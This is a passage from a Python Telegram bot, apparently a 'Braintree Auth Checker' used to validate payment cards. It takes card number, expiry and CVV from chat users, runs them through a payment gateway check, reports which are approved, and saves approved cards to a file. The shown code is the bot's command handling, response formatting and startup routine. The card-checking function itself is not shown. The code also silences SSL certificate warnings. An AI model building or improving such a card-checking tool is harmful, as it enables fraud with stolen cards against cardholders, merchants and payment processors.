        await update.message.reply_text(
            "❌ <b>Invalid Card Format</b>\n\n"
            "Please use format: <code>CC|MM|YY|CVV</code>\n"
            "Example: <code>4532015112830366|12|2025|123</code>",
            parse_mode='HTML'
        )
        return
    
    # Send checking message
    checking_msg = await update.message.reply_text(
        f"🔄 <b>Checking Card...</b>\n\n"
        f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n"
        f"🔐 <b>Gateway:</b> {GATE}\n\n"
        f"⏳ Please wait...",
        parse_mode='HTML'
    )
    
    # Check the card
    result = check_card(lista)
    
    # Update statistics
    update_stats(user_id, result["Status"])
    
    # Format response message
    if "𝗔𝗽𝗽𝗿𝗼𝘃𝗲𝗱" in result["Status"]:
        response_message = (
            f"✅ <b>APPROVED</b> ✅\n\n"
            f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n\n"
            f"📝 <b>Response:</b> {result['Response']}\n"
            f"⏱ <b>Time:</b> {result['Took']}s\n"
            f"🔄 <b>Retries:</b> {result['Retries']}\n"
            f"🔐 <b>Gateway:</b> {GATE}\n"
            f"👤 <b>Checked by:</b> {update.effective_user.first_name}\n\n"
            f"💾 <b>Saved to:</b> Braintree_Auth.txt"
        )
    else:
        response_message = (
            f"❌ <b>DECLINED</b> ❌\n\n"
            f"💳 <code>{cc}|{mes}|{ano}|{cvv}</code>\n\n"
            f"📝 <b>Response:</b> {result['Response']}\n"
            f"⏱ <b>Time:</b> {result['Took']}s\n"
            f"🔄 <b>Retries:</b> {result['Retries']}\n"
            f"🔐 <b>Gateway:</b> {GATE}\n"
            f"👤 <b>Checked by:</b> {update.effective_user.first_name}"
        )
    
    # Edit the checking message with result
    await checking_msg.edit_text(response_message, parse_mode='HTML')


async def error_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle errors"""
    logger.error(f"Update {update} caused error {context.error}")
    
    if update and update.effective_message:
        await update.effective_message.reply_text(
            "❌ <b>An error occurred!</b>\n\n"
            "Please try again later or contact admin.",
            parse_mode='HTML'
        )


def main():
    """Main entry point - Start the Telegram bot"""
    # Disable SSL warnings
    import urllib3
    urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
    
    # Check if bot token is set
    if BOT_TOKEN == "YOUR_BOT_TOKEN_HERE":
        print("❌ ERROR: Please set your BOT_TOKEN in the script!")
        print("Get your token from @BotFather on Telegram")
        return
    
    print("🤖 Starting Braintree Auth Checker Bot...")
    print(f"🔐 Gateway: {GATE}")
    print(f"👨‍💻 Credits: {CREDITS}")
    print("⏳ Initializing...\n")
    
    # Create application
    application = Application.builder().token(BOT_TOKEN).build()
    
    # Add handlers
    application.add_handler(CommandHandler("start", start_command))
    application.add_handler(CommandHandler("help", help_command))
    application.add_handler(CommandHandler("stats", stats_command))
    application.add_handler(CommandHandler("check", check_command))
    application.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_message))
    
    # Add error handler
    application.add_error_handler(error_handler)
    
    # Start the bot
    print("✅ Bot started successfully!")
    print("🚀 Bot is now running... Press Ctrl+C to stop.\n")
    
    application.run_polling(allowed_updates=Update.ALL_TYPES)


if __name__ == "__main__":
    main()
